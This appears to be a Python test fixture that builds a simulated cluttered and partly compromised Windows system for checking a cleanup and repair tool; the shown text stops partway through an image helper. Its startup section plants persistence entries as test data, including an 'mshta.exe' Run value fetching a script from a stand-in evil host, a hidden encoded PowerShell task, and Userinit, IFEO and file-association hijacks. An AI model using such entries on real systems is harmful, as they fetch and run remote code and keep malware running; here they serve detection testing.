"""造一台“脏”的模拟 Windows，用于回测。

返回 expect：每类问题埋了多少个、哪些是正常项不能被误删，测试用它核对。
"""
from __future__ import annotations

import io
import json
import os
import random
import time

from .backend.base import REG_BINARY, REG_DWORD, REG_EXPAND_SZ, REG_SZ
from .backend.sim import SimBackend
from .common import make_sparse
from .modules.startup import make_lnk

U = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall"
IS = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings"


def _touch(be, winpath, data: bytes = b"x", age_days: float = 0):
    p = be.host_path(winpath)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(data)
    if age_days:
        t = time.time() - age_days * 86400
        os.utime(p, (t, t))
    return p


def build(root: str, seed: int = 7, with_images: bool = True) -> tuple[SimBackend, dict]:
    rnd = random.Random(seed)
    be = SimBackend(root)
    E = {}

    # ---------- 正常系统文件 ----------
    for f in ("explorer.exe", "System32\\userinit.exe", "System32\\notepad.exe", "System32\\rundll32.exe",
              "System32\\msiexec.exe", "System32\\svchost.exe", "System32\\mshta.exe"):
        _touch(be, "C:\\Windows\\" + f, b"MZ")
    _touch(be, "C:\\Program Files\\GoodApp\\good.exe", b"MZ good")
    _touch(be, "C:\\Program Files\\GoodApp\\uninst.exe", b"MZ")
    _touch(be, "C:\\Program Files (x86)\\Tencent\\WeChat\\WeChat.exe", b"MZ")
    _touch(be, "C:\\Program Files\\GoodApp\\helper.dll", b"MZ")

    # ---------- 注册表：正常项 ----------
    be.reg_set(f"{U}\\GoodApp", "DisplayName", REG_SZ, "GoodApp 好软件")
    be.reg_set(f"{U}\\GoodApp", "InstallLocation", REG_SZ, "C:\\Program Files\\GoodApp")
    be.reg_set(f"{U}\\GoodApp", "UninstallString", REG_SZ, '"C:\\Program Files\\GoodApp\\uninst.exe" /S')
    be.reg_set(f"{U}\\{{11111111-2222-3333-4444-555555555555}}", "DisplayName", REG_SZ, "MSI 正常软件")
    be.reg_set(f"{U}\\{{11111111-2222-3333-4444-555555555555}}", "UninstallString", REG_SZ,
               "MsiExec.exe /X{11111111-2222-3333-4444-555555555555}")
    be.reg_set(f"{U}\\KB5034441", "DisplayName", REG_SZ, "系统更新")
    be.reg_set(f"{U}\\KB5034441", "UninstallString", REG_SZ, "C:\\gone\\x.exe")
    # ---------- 注册表：失效项 ----------
    bad_uninst = ["OldPlayer", "迅雷残留", "360Zip"]
    for n in bad_uninst:
        be.reg_set(f"{U}\\{n}", "DisplayName", REG_SZ, n)
        be.reg_set(f"{U}\\{n}", "InstallLocation", REG_SZ, f"C:\\Program Files\\{n}")
        be.reg_set(f"{U}\\{n}", "UninstallString", REG_SZ, f'"C:\\Program Files\\{n}\\uninstall.exe"')
    be.reg_set(f"{U}\\EmptyOne", "EstimatedSize", REG_DWORD, 0)  # 空卸载项
    # 真机上见过：Edge 更新程序只留版本号和 NoRemove，不能当空记录删
    be.reg_set(f"{U}\\Edge Update Marker", "Version", REG_SZ, "1.3.331.7")
    be.reg_set(f"{U}\\Edge Update Marker", "NoRemove", REG_DWORD, 1)
    ap = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths"
    be.reg_set(f"{ap}\\good.exe", "", REG_SZ, "C:\\Program Files\\GoodApp\\good.exe")
    be.reg_set(f"{ap}\\gone.exe", "", REG_SZ, "C:\\Program Files\\Gone\\gone.exe")
    sd = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SharedDLLs"
    be.reg_set(sd, "C:\\Program Files\\GoodApp\\helper.dll", REG_DWORD, 1)
    be.reg_set(sd, "C:\\Program Files\\Gone\\a.dll", REG_DWORD, 1)
    be.reg_set(sd, "C:\\Program Files\\Gone\\b.dll", REG_DWORD, 2)
    mui = "HKCU\\Software\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\MuiCache"
    be.reg_set(mui, "C:\\Program Files\\GoodApp\\good.exe.FriendlyAppName", REG_SZ, "Good")
    be.reg_set(mui, "C:\\Users\\gong\\Downloads\\setup_old.exe.FriendlyAppName", REG_SZ, "Old setup")
    cl = "HKLM\\SOFTWARE\\Classes"
    be.reg_set(f"{cl}\\.good", "", REG_SZ, "GoodApp.Doc")
    be.reg_set(f"{cl}\\GoodApp.Doc\\shell\\open\\command", "", REG_SZ, '"C:\\Program Files\\GoodApp\\good.exe" "%1"')
    be.reg_set(f"{cl}\\.zzz", "", REG_SZ, "Missing.Type")
    be.reg_set(f"{cl}\\OldPlayer.mp4\\shell\\open\\command", "", REG_SZ, '"C:\\Program Files\\OldPlayer\\p.exe" "%1"')
    be.reg_set(f"{cl}\\.mp4", "", REG_SZ, "OldPlayer.mp4")
    # 受保护键里放一个“看起来失效”的值，确保不被动
    be.reg_set("HKLM\\SYSTEM\\CurrentControlSet\\Services\\gonedrv", "ImagePath", REG_EXPAND_SZ, "C:\\gone.sys")
    E["registry"] = {"失效卸载项": 3, "空卸载项": 1, "失效程序路径": 1, "失效共享 DLL": 2,
                     "失效程序缓存": 1, "失效文件关联": 1, "失效打开方式": 1}

    # ---------- 启动项 ----------
    run = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    hrun = "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
    be.reg_set(run, "GoodApp", REG_SZ, '"C:\\Program Files\\GoodApp\\good.exe" /tray')
    be.reg_set(hrun, "WeChat", REG_SZ, '"C:\\Program Files (x86)\\Tencent\\WeChat\\WeChat.exe" -autorun')
    be.reg_set(run, "OldPlayerTray", REG_SZ, "C:\\Program Files\\OldPlayer\\tray.exe")   # 失效
    _touch(be, "C:\\Users\\gong\\AppData\\Local\\Temp\\a8f3k2l9q0zx.exe", b"MZ evil")
    be.reg_set(run, "svch0st", REG_SZ, "C:\\Users\\gong\\AppData\\Local\\Temp\\a8f3k2l9q0zx.exe")  # 可疑
    be.reg_set(hrun, "Updater", REG_SZ, "mshta.exe http://evil.example/x.hta")  # 可疑
    # 已被禁用的一项
    be.reg_set("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run",
               "GoodApp", REG_BINARY, bytes([3]) + bytes(11))
    sf = be.expand("%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup")
    p = be.host_path(sf)
    os.makedirs(p, exist_ok=True)
    with open(os.path.join(p, "GoodApp.lnk"), "wb") as f:
        f.write(make_lnk("C:\\Program Files\\GoodApp\\good.exe"))
    with open(os.path.join(p, "Ghost.lnk"), "wb") as f:
        f.write(make_lnk("C:\\Program Files\\Ghost\\ghost.exe"))
    task_xml = """<?xml version="1.0" encoding="UTF-16"?>
<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
<Settings><Enabled>true</Enabled></Settings><Actions><Exec><Command>{cmd}</Command><Arguments>{args}</Arguments></Exec></Actions></Task>"""
    for name, cmd, args in (("GoodAppUpdate", "C:\\Program Files\\GoodApp\\good.exe", "/update"),
                            ("SysHelper", "powershell.exe", "-w hidden -enc SQBFAFgA"),
                            ("Microsoft\\Windows\\Defrag", "C:\\Windows\\System32\\defrag.exe", "")):
        _touch(be, f"C:\\Windows\\System32\\Tasks\\{name}", task_xml.format(cmd=cmd, args=args).encode("utf-16"))
    svc = "HKLM\\SYSTEM\\CurrentControlSet\\Services"
    for n, img, start in (("GoodSvc", '"C:\\Program Files\\GoodApp\\good.exe" -svc', 2),
                          ("Spooler", "C:\\Windows\\System32\\spoolsv.exe", 2),
                          ("BadSvc", "C:\\ProgramData\\x\\bad.exe", 2),
                          ("ManualSvc", "C:\\Program Files\\GoodApp\\good.exe", 3)):
        be.reg_set(f"{svc}\\{n}", "ImagePath", REG_EXPAND_SZ, img)
        be.reg_set(f"{svc}\\{n}", "Start", REG_DWORD, start)
        be.reg_set(f"{svc}\\{n}", "Type", REG_DWORD, 0x10)
    wl = "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"
    be.reg_set(wl, "Shell", REG_SZ, "explorer.exe")
    be.reg_set(wl, "Userinit", REG_SZ, "C:\\Windows\\system32\\userinit.exe,C:\\Users\\Public\\x.exe")
    be.reg_set("HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\360tray.exe",
               "Debugger", REG_SZ, "C:\\Windows\\System32\\svchost.exe")
    E["startup"] = {"run_total": 5, "folder_total": 2, "task_total": 2, "service_total": 2,
                    "hijack_total": 2, "suspicious": {"svch0st", "Updater", "\\SysHelper", "BadSvc"}}

    # ---------- 网络：失效代理导致断网 ----------
    be.reg_set(IS, "ProxyEnable", REG_DWORD, 1)
    be.reg_set(IS, "ProxyServer", REG_SZ, "127.0.0.1:7890")   # 代理软件已卸载，端口没人监听
    be.reg_set(IS, "AutoConfigURL", REG_SZ, "http://127.0.0.1:1080/pac")
    be.reg_set("HKCU\\Environment", "HTTP_PROXY", REG_SZ, "http://127.0.0.1:7890")
    be.reg_set("HKCU\\Environment", "Path", REG_EXPAND_SZ, "%USERPROFILE%\\bin")
    be.reg_set("HKCU\\Software\\Policies\\Microsoft\\Internet Explorer\\Control Panel", "Proxy", REG_DWORD, 1)
    be.net["winhttp_proxy"] = "10.9.9.9:3128"
    be.net["adapters_dns"] = {"以太网": ["45.77.1.2"], "WLAN": ["223.5.5.5"]}
    be.net["bad_dns"] = ["45.77.1.2"]
    be.net["winsock_corrupted"] = False
    _touch(be, "C:\\Windows\\System32\\drivers\\etc\\hosts",
           ("127.0.0.1 localhost\n"
            "1.2.3.4 www.baidu.com\n"
            "5.6.7.8 dns.msftncsi.com www.msftconnecttest.com\n"
            "0.0.0.0 ad.doubleclick.net\n"
            "127.0.0.1 update.microsoft.com\n").encode())
    E["network"] = {"失效代理": 4, "策略锁定代理": 1, "hosts 劫持": 2, "hosts 屏蔽": 1, "可疑 DNS": 1}

    # ---------- 垃圾文件 ----------
    junk_bytes = {}

    def junk(cat, path, size, age):
        _touch(be, path, os.urandom(size), age)
        junk_bytes[cat] = junk_bytes.get(cat, 0) + size

    for i in range(20):
        junk("用户临时文件", f"%TEMP%\\tmp{i}.tmp".replace("%TEMP%", be.expand("%TEMP%")), 10_000, 3)
    _touch(be, be.expand("%TEMP%") + "\\installing_now.tmp", b"x" * 5000, 0)   # 太新，不删
    E["temp_new_kept"] = be.expand("%TEMP%") + "\\installing_now.tmp"
    _touch(be, be.expand("%TEMP%") + "\\locked.tmp", b"x" * 7000, 5)
    be.net["locked_files"].append((be.expand("%TEMP%") + "\\locked.tmp").lower())
    junk("系统临时文件", "C:\\Windows\\Temp\\cab_1.tmp", 50_000, 10)
    junk("Windows 更新缓存", "C:\\Windows\\SoftwareDistribution\\Download\\abc\\update.cab", 300_000, 30)
    junk("缩略图缓存", be.expand("%LOCALAPPDATA%\\Microsoft\\Windows\\Explorer\\thumbcache_256.db"), 80_000, 2)
    _touch(be, be.expand("%LOCALAPPDATA%\\Microsoft\\Windows\\Explorer\\ExplorerStartupLog.etl"), b"keep", 2)
    junk("崩溃转储", "C:\\Windows\\Minidump\\122326-01.dmp", 120_000, 5)
    junk("内存转储 MEMORY.DMP", "C:\\Windows\\MEMORY.DMP", 400_000, 5)
    junk("系统日志", "C:\\Windows\\Logs\\CBS\\CbsPersist_2025.log", 60_000, 30)
    _touch(be, "C:\\Windows\\Logs\\CBS\\CBS.log", b"x" * 100, 0)  # 当前日志，太新
    junk("Chrome 缓存", be.expand("%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Cache\\Cache_Data\\f_000001"), 90_000, 1)
    junk("Chrome 缓存", be.expand("%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Profile 1\\Code Cache\\js\\abc"), 30_000, 1)
    junk("回收站", "C:\\$Recycle.Bin\\S-1-5-21-1000\\$RABC123.docx", 70_000, 4)
    _touch(be, "C:\\$Recycle.Bin\\S-1-5-21-1000\\desktop.ini", b"[.ShellClassInfo]")
    junk("预读取文件", "C:\\Windows\\Prefetch\\CHROME.EXE-1234.pf", 20_000, 3)
    _touch(be, "C:\\Windows\\System32\\config\\SYSTEM", b"hive")  # 不能碰
    E["junk"] = junk_bytes

    # ---------- 重复文件 ----------
    docs = be.expand("%USERPROFILE%")
    big = os.urandom(300_000)
    _touch(be, docs + "\\Documents\\报告.docx", big, 100)
    _touch(be, docs + "\\Desktop\\报告 - 副本.docx", big, 50)
    _touch(be, docs + "\\Downloads\\报告(1).docx", big, 10)
    small = b"hello world\n" * 10
    _touch(be, docs + "\\Documents\\a.txt", small)
    _touch(be, docs + "\\Documents\\b.txt", small)
    # 同大小、同头部但尾部不同（必须不被判为重复）
    head = os.urandom(70_000)
    _touch(be, docs + "\\Documents\\v1.bin", head + b"A" * 1000)
    _touch(be, docs + "\\Documents\\v2.bin", head + b"B" * 1000)
    # 同大小不同内容
    _touch(be, docs + "\\Documents\\r1.dat", os.urandom(5000))
    _touch(be, docs + "\\Documents\\r2.dat", os.urandom(5000))
    E["dupfile"] = {"groups": 2, "wasted": 300_000 * 2 + len(small)}

    # ---------- 重复图片 ----------
    if with_images:
        E["dupimage"] = _make_images(be, docs + "\\Pictures", rnd)
    # ---------- 右键菜单 ----------
    hc, uc = "HKLM\\SOFTWARE\\Classes", "HKCU\\Software\\Classes"
    be.reg_set(f"{hc}\\*\\shell\\OldPlay", "MUIVerb", REG_SZ, "用旧播放器打开")
    be.reg_set(f"{hc}\\*\\shell\\OldPlay\\command", "", REG_SZ, '"C:\\Program Files\\OldPlayer\\op.exe" "%1"')
    be.reg_set(f"{hc}\\Directory\\Background\\shell\\GoodApp", "", REG_SZ, "用 GoodApp 打开")
    be.reg_set(f"{hc}\\Directory\\Background\\shell\\GoodApp\\command", "", REG_SZ,
               '"C:\\Program Files\\GoodApp\\good.exe" "%V"')
    be.reg_set(f"{uc}\\Directory\\shell\\VSCode", "", REG_SZ, "Open with Code")
    be.reg_set(f"{uc}\\Directory\\shell\\VSCode\\command", "", REG_SZ,
               '"%USERPROFILE%\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe" "%1"')
    good, bad1, bad2 = ("{6A1B2C3D-0000-4000-8000-000000000001}", "{6A1B2C3D-0000-4000-8000-000000000002}",
                        "{6A1B2C3D-0000-4000-8000-000000000003}")
    be.reg_set(f"{hc}\\*\\shellex\\ContextMenuHandlers\\GoodExt", "", REG_SZ, good)
    be.reg_set(f"{hc}\\CLSID\\{good}", "", REG_SZ, "GoodApp 右键扩展")
    be.reg_set(f"{hc}\\CLSID\\{good}\\InprocServer32", "", REG_SZ, "C:\\Program Files\\GoodApp\\helper.dll")
    be.reg_set(f"{hc}\\AllFilesystemObjects\\shellex\\ContextMenuHandlers\\OldZip", "", REG_SZ, bad1)
    be.reg_set(f"{hc}\\CLSID\\{bad1}", "", REG_SZ, "旧压缩软件右键扩展")
    be.reg_set(f"{hc}\\CLSID\\{bad1}\\InprocServer32", "", REG_SZ, "C:\\Program Files\\360Zip\\ext64.dll")
    be.reg_set(f"{hc}\\Folder\\shellex\\ContextMenuHandlers\\{bad2}", "", REG_SZ, "")
    E["contextmenu"] = {"total": 6, "dead": 4, "dead_titles": {"用旧播放器打开", "Open with Code",
                                                              "旧压缩软件右键扩展", bad2}}

    # ---------- 浏览器主页/搜索被篡改 ----------
    chrome = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
    edge = "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"
    ff = "C:\\Program Files\\Mozilla Firefox\\firefox.exe"
    for x in (chrome, edge, ff):
        _touch(be, x, b"MZ")
    desk = be.expand("%USERPROFILE%\\Desktop")
    _touch(be, desk + "\\Google Chrome.lnk",
           make_lnk(chrome, args="--profile-directory=Default http://www.hao123.com/?tn=99887766_hao_pg", idlist_only=True))
    _touch(be, desk + "\\Microsoft Edge.lnk", make_lnk(edge, args="https://portal.example-corp.com/"))
    _touch(be, be.expand("%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Firefox.lnk"), make_lnk(ff))
    pol = "HKLM\\SOFTWARE\\Policies"
    be.reg_set(f"{pol}\\Google\\Chrome", "HomepageLocation", REG_SZ, "https://www.2345.com/?k35261")
    be.reg_set(f"{pol}\\Google\\Chrome", "RestoreOnStartup", REG_DWORD, 4)
    be.reg_set(f"{pol}\\Google\\Chrome\\ExtensionInstallForcelist", "1", REG_SZ,
               "abcdefghijklmnopabcdefghijklmnop;https://clients2.google.com/service/update2/crx")
    be.reg_set(f"{pol}\\Microsoft\\Edge\\RestoreOnStartupURLs", "1", REG_SZ, "https://intranet.example-corp.com/")
    be.reg_set("HKCU\\Software\\Microsoft\\Internet Explorer\\Main", "Start Page", REG_SZ,
               "http://www.duba.com/?f=hao_x")
    be.reg_set("HKCU\\Software\\Microsoft\\Internet Explorer\\Main", "Search Page", REG_SZ,
               "https://www.bing.com/")
    _touch(be, be.expand("%APPDATA%\\Mozilla\\Firefox\\Profiles\\ab12cd.default-release\\user.js"),
           ('user_pref("browser.startup.homepage", "https://hao.360.com/?src=lm&ls=n1");\n'
            'user_pref("general.smoothScroll", true);\n').encode())
    _touch(be, be.expand("%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Preferences"),
           json.dumps({"homepage": "https://www.hao123.com/?tn=88093251_hao_pg",
                       "session": {"restore_on_startup": 4, "startup_urls": ["https://www.bing.com/"]}}).encode())
    E["browser"] = {"total": 8, "selected": {"Google Chrome（Chrome）", "Chrome 主页被策略锁定", "IE 起始页",
                                             "Firefox user.js"}}

    # ---------- 系统服务 ----------
    svc = "HKLM\\SYSTEM\\CurrentControlSet\\Services"
    for name, start in (("DiagTrack", 2), ("dmwappushservice", 3), ("RetailDemo", 3), ("RemoteRegistry", 2),
                        ("MapsBroker", 2), ("Spooler", 2), ("WSearch", 2), ("Fax", 3), ("XblGameSave", 3)):
        be.reg_set(f"{svc}\\{name}", "Start", REG_DWORD, start)
        be.reg_set(f"{svc}\\{name}", "Type", REG_DWORD, 0x20)
        be.reg_set(f"{svc}\\{name}", "ImagePath", REG_EXPAND_SZ, "%SystemRoot%\\System32\\svchost.exe -k netsvcs")
    be.reg_set(f"{svc}\\MapsBroker", "DelayedAutostart", REG_DWORD, 1)
    E["services"] = {"total": 6, "selected": {"DiagTrack", "RetailDemo", "RemoteRegistry"}}

    # ---------- 隐私痕迹 ----------
    exp = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer"
    be.reg_set(f"{exp}\\RunMRU", "a", REG_SZ, "cmd\\1")
    be.reg_set(f"{exp}\\RunMRU", "b", REG_SZ, "regedit\\1")
    be.reg_set(f"{exp}\\RunMRU", "MRUList", REG_SZ, "ba")
    be.reg_set(f"{exp}\\TypedPaths", "url1", REG_SZ, "D:\\私人\\工资单")
    be.reg_set(f"{exp}\\RecentDocs", "0", REG_BINARY, "工资.xlsx".encode("utf-16-le"))
    be.reg_set(f"{exp}\\RecentDocs\\.xlsx", "0", REG_BINARY, "工资.xlsx".encode("utf-16-le"))
    rec = be.expand("%APPDATA%\\Microsoft\\Windows\\Recent")
    for n in ("工资.xlsx.lnk", "体检报告.pdf.lnk"):
        _touch(be, rec + "\\" + n, make_lnk("D:\\私人\\" + n[:-4]))
    _touch(be, rec + "\\AutomaticDestinations\\5f7b5f1e01b83767.automaticDestinations-ms", b"jl")
    E["privacy"] = {"total": 6, "selected": 4}

    # ---------- 大文件、空文件夹（稀疏文件，不占真实空间） ----------
    def _sparse(wp, mb):
        hp = be.host_path(wp)
        os.makedirs(os.path.dirname(hp), exist_ok=True)
        with open(hp, "wb") as f:
            make_sparse(f, int(mb * 2**20))
    prof = be.expand("%USERPROFILE%")
    _sparse(prof + "\\Downloads\\Windows11_23H2.iso", 5200)
    _sparse(prof + "\\Videos\\婚礼录像_原片.mp4", 2300)
    _sparse(prof + "\\Downloads\\微信安装包.exe", 180)
    _sparse("C:\\pagefile.sys", 4096)
    for d in (prof + "\\Documents\\新建文件夹\\新建文件夹 (2)", prof + "\\Documents\\项目\\旧版本",
              prof + "\\AppData\\Local\\SomeApp\\cache", "C:\\Windows\\Temp\\emptyx"):
        os.makedirs(be.host_path(d), exist_ok=True)
    _touch(be, prof + "\\Documents\\项目\\说明.txt", "项目说明".encode())
    E["diskspace"] = {"big": 4, "big_user": 3,
                      "empty": {prof + "\\Documents\\新建文件夹", prof + "\\Documents\\项目\\旧版本"}}

    # ---------- 开机速度（系统“诊断-性能”日志的模拟数据） ----------
    wc = "C:\\Program Files (x86)\\Tencent\\WeChat\\WeChat.exe"
    be.net["boot_events"] = {
        "boots": [{"time": f"2026-12-{d:02d} 08:0{d % 10}:00", "ms": ms, "main_ms": ms * 6 // 10}
                  for d, ms in ((20, 41000), (21, 47500), (22, 52300), (23, 66800))],
        "slow": [{"name": "微信", "path": wc, "ms": 4200, "kind": "程序"},
                 {"name": "GoodApp", "path": "C:\\Program Files\\GoodApp\\good.exe", "ms": 800, "kind": "程序"},
                 {"name": "Print Spooler", "path": "spoolsv.exe", "ms": 1500, "kind": "服务"}]}
    be.reg_set("HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power", "HiberbootEnabled", REG_DWORD, 0)

    # ---------- 断网急救：网卡、网络服务、IPv6、代理扩展 ----------
    be.net["adapters"] = [{"name": "以太网", "status": "up", "hw": True, "desc": "Realtek PCIe GbE", "ip": ["192.168.1.23"]},
                          {"name": "WLAN", "status": "disabled", "hw": True, "desc": "Intel Wi-Fi 6 AX201", "ip": []}]
    be.reg_set("HKLM\\SYSTEM\\CurrentControlSet\\Services\\Dnscache", "Start", REG_DWORD, 4)   # 被禁用
    be.reg_set("HKLM\\SYSTEM\\CurrentControlSet\\Services\\Dhcp", "Start", REG_DWORD, 2)       # 正常
    be.reg_set("HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip6\\Parameters", "DisabledComponents", REG_DWORD, 0xFF)
    ext = be.expand("%LOCALAPPDATA%") + "\\Google\\Chrome\\User Data\\Default\\Extensions"
    _touch(be, ext + "\\abcdefghijklmnopabcdefghijklmnop\\1.2.0_0\\manifest.json", json.dumps(
        {"name": "__MSG_extName__", "default_locale": "en", "permissions": ["proxy", "storage"]}).encode())
    _touch(be, ext + "\\abcdefghijklmnopabcdefghijklmnop\\1.2.0_0\\_locales\\en\\messages.json",
           json.dumps({"extName": {"message": "Free VPN Proxy"}}).encode())
    _touch(be, ext + "\\ponmlkjihgfedcbaponmlkjihgfedcba\\3.0_0\\manifest.json", json.dumps(
        {"name": "广告拦截", "permissions": ["storage", "tabs"]}, ensure_ascii=False).encode())
    _touch(be, ext + "\\qrstuvwxyzabcdefqrstuvwxyzabcdef\\2.1_0\\manifest.json", json.dumps(
        {"name": "超级导航", "chrome_settings_overrides": {"homepage": "https://www.hao123.com/?tn=bundle",
                                                       "search_provider": {"search_url": "https://www.2345.com/s?q={searchTerms}"}}},
        ensure_ascii=False).encode())
    _touch(be, ext + "\\mnbvcxzlkjhgfdsamnbvcxzlkjhgfdsa\\1.0_0\\manifest.json", json.dumps(
        {"name": "Momentum Tab", "chrome_url_overrides": {"newtab": "index.html"}}).encode())
    E["browser_ext"] = {"hijack": "超级导航", "benign": "Momentum Tab"}
    E["network_more"] = {"WLAN": "medium-unselected", "Dnscache": "selected", "IPv6": "unselected", "ext": "Free VPN Proxy"}

    # ---------- 系统修复：被禁用的工具、被改的文件关联 ----------
    cls = "HKLM\\SOFTWARE\\Classes"
    for ext, prog in ((".exe", "exefile"), (".bat", "batfile"), (".lnk", "lnkfile"), (".reg", "regfile")):
        be.reg_set(f"{cls}\\{ext}", "", REG_SZ, prog)
    be.reg_set(f"{cls}\\exefile\\shell\\open\\command", "", REG_SZ, '"%1" %*')
    be.reg_set(f"{cls}\\regfile\\shell\\open\\command", "", REG_SZ, 'regedit.exe "%1"')
    be.reg_set(f"{cls}\\lnkfile", "IsShortcut", REG_SZ, "")
    be.reg_set(f"{cls}\\txtfile\\shell\\open\\command", "", REG_EXPAND_SZ, "%SystemRoot%\\system32\\NOTEPAD.EXE %1")
    bad = be.expand("%APPDATA%") + "\\svch0st.exe"
    _touch(be, bad, b"MZ svch0st fake")
    be.reg_set(f"{cls}\\batfile\\shell\\open\\command", "", REG_SZ, f'"{bad}" "%1" %*')   # 坏
    be.reg_set(f"{cls}\\.reg", "", REG_SZ, "txtfile")                                    # 坏
    be.reg_set("HKCU\\Software\\Classes\\exefile\\shell\\open\\command", "", REG_SZ, f'"{bad}" "%1" %*')  # 坏
    pol = "Software\\Microsoft\\Windows\\CurrentVersion\\Policies"
    be.reg_set(f"HKCU\\{pol}\\System", "DisableTaskMgr", REG_DWORD, 1)
    be.reg_set(f"HKCU\\{pol}\\System", "DisableRegistryTools", REG_DWORD, 2)
    be.reg_set(f"HKCU\\{pol}\\Explorer", "NoRun", REG_DWORD, 0)            # 0 = 没禁用
    be.reg_set(f"HKCU\\{pol}\\Explorer", "DisallowRun", REG_DWORD, 1)
    be.reg_set(f"HKCU\\{pol}\\Explorer\\DisallowRun", "1", REG_SZ, "MsMpEng.exe")
    be.reg_set(f"HKCU\\{pol}\\Explorer\\DisallowRun", "2", REG_SZ, "拂尘.exe")
    be.reg_set(f"HKLM\\{pol}\\Explorer", "NoFolderOptions", REG_DWORD, 1)  # 整机策略，默认不勾
    be.reg_set("HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced\\Folder\\Hidden\\SHOWALL",
               "CheckedValue", REG_DWORD, 0)
    E["sysrepair"] = {"total": 8, "selected": 7}

    # ---------- 软件卸载残留 ----------
    _touch(be, "C:\\Program Files\\FooEditor\\config.ini", b"[ui]", age_days=200)
    _touch(be, "C:\\Program Files\\FooEditor\\logs\\2025.log", b"log" * 1000, age_days=210)
    be.reg_set("HKCU\\Software\\FooEditor\\Recent", "File1", REG_SZ, "D:\\a.txt")
    _touch(be, "%APPDATA%\\BarTool\\settings.json".replace("%APPDATA%", be.expand("%APPDATA%")), b"{\"bar\": 1}")
    _touch(be, "C:\\Program Files\\PortableX\\px.exe", b"MZ portable x", age_days=400)
    be.reg_set("HKCU\\Software\\ZedSoft", "Lang", REG_SZ, "zh")
    _touch(be, be.expand("%APPDATA%") + "\\GoodApp\\prefs.json", b"{\"good\": 1}", age_days=300)
    be.reg_set("HKCU\\Software\\GoodApp", "Theme", REG_SZ, "dark")
    E["leftovers"] = {"dirs_selected": {"FooEditor", "SomeApp"}, "keys_selected": {"FooEditor"},
                      "unselected": {"BarTool", "PortableX", "ZedSoft"},
                      "kept": {"GoodApp", "Mozilla Firefox"}}

    # ---------- 第三批：去广告开关、常见问题一键修 ----------
    be.reg_set("HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "CurrentBuildNumber", REG_SZ, "22631")
    cdm = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\ContentDeliveryManager"
    for n in ("SubscribedContent-338388Enabled", "SystemPaneSuggestionsEnabled", "SilentInstalledAppsEnabled",
              "RotatingLockScreenOverlayEnabled", "SoftLandingEnabled"):
        be.reg_set(cdm, n, REG_DWORD, 1)
    be.reg_set("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\AdvertisingInfo", "Enabled", REG_DWORD, 1)
    be.reg_set("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced", "HideFileExt", REG_DWORD, 1)
    ex = be.expand("%LOCALAPPDATA%")
    _touch(be, ex + "\\IconCache.db", b"icon cache legacy" * 300, 40)
    _touch(be, ex + "\\Microsoft\\Windows\\Explorer\\iconcache_32.db", b"icon cache 32" * 500, 40)
    _touch(be, ex + "\\Microsoft\\Windows\\Explorer\\iconcache_256.db", b"icon cache 256" * 900, 40)
    _touch(be, "C:\\Windows\\System32\\catroot2\\edb.log", b"catroot2 log", 20)
    _touch(be, ex + "\\Packages\\Microsoft.WindowsStore_8wekyb3d8bbwe\\LocalCache\\store.dat", b"store cache", 5)
    E["fixtools"] = {"icon_files": 3, "thumb_files": 1}
    # C 盘瘦身：休眠打开（完整大小）、组件存储可清理、保留的存储打开
    be.net["ram"] = 16 * 1024 ** 2
    be.net["hibernate"] = {"enabled": True, "type": "full"}
    with open(be.host_path("C:\\hiberfil.sys"), "wb") as f:
        make_sparse(f, 12 * 1024 ** 2)
    be.net["component_store"] = {"size": 7_800_000_000, "reclaimable": 3, "recommended": True}
    be.net["reserved_storage"] = "enabled"
    _touch(be, "C:\\Windows\\SystemApps\\MicrosoftWindows.Client.AIX_cw5n1h2txyewy\\AppxManifest.xml", b"<aix/>", 30)

    be.save()  # 必须在最后：之后写入的内容不会落盘
    # ---------- 误删恢复用：一块小小的 D 盘映像 ----------
    from .backend.sim_ntfs import demo_image
    os.makedirs(os.path.join(root, ".ntfs"), exist_ok=True)
    with open(os.path.join(root, ".ntfs", "D.img"), "wb") as f:
        f.write(demo_image())
    os.makedirs(os.path.join(root, "D"), exist_ok=True)
    # 一个 U 盘（FAT32）：删掉的照片、文档、文件夹，还有格式化前留下的
    from .backend.sim_fat import demo_usb
    with open(os.path.join(root, ".ntfs", "F.img"), "wb") as f:
        f.write(demo_usb())
    os.makedirs(os.path.join(root, "F"), exist_ok=True)
    return be, E


def _make_images(be, folder, rnd):
    from PIL import Image, ImageDraw, ImageEnhance, ImageFilter
    import numpy as np
    out_dir = be.host_path(folder)
    os.makedirs(out_dir, exist_ok=True)

    def scene(seed):
        r = random.Random(seed)
        w, h = 1200, 900
        # 渐变背景 + 随机色块 + 噪声纹理，接近真实照片的结构
        y = np.linspace(0, 1, h)[:, None]
        base = np.zeros((h, w, 3))
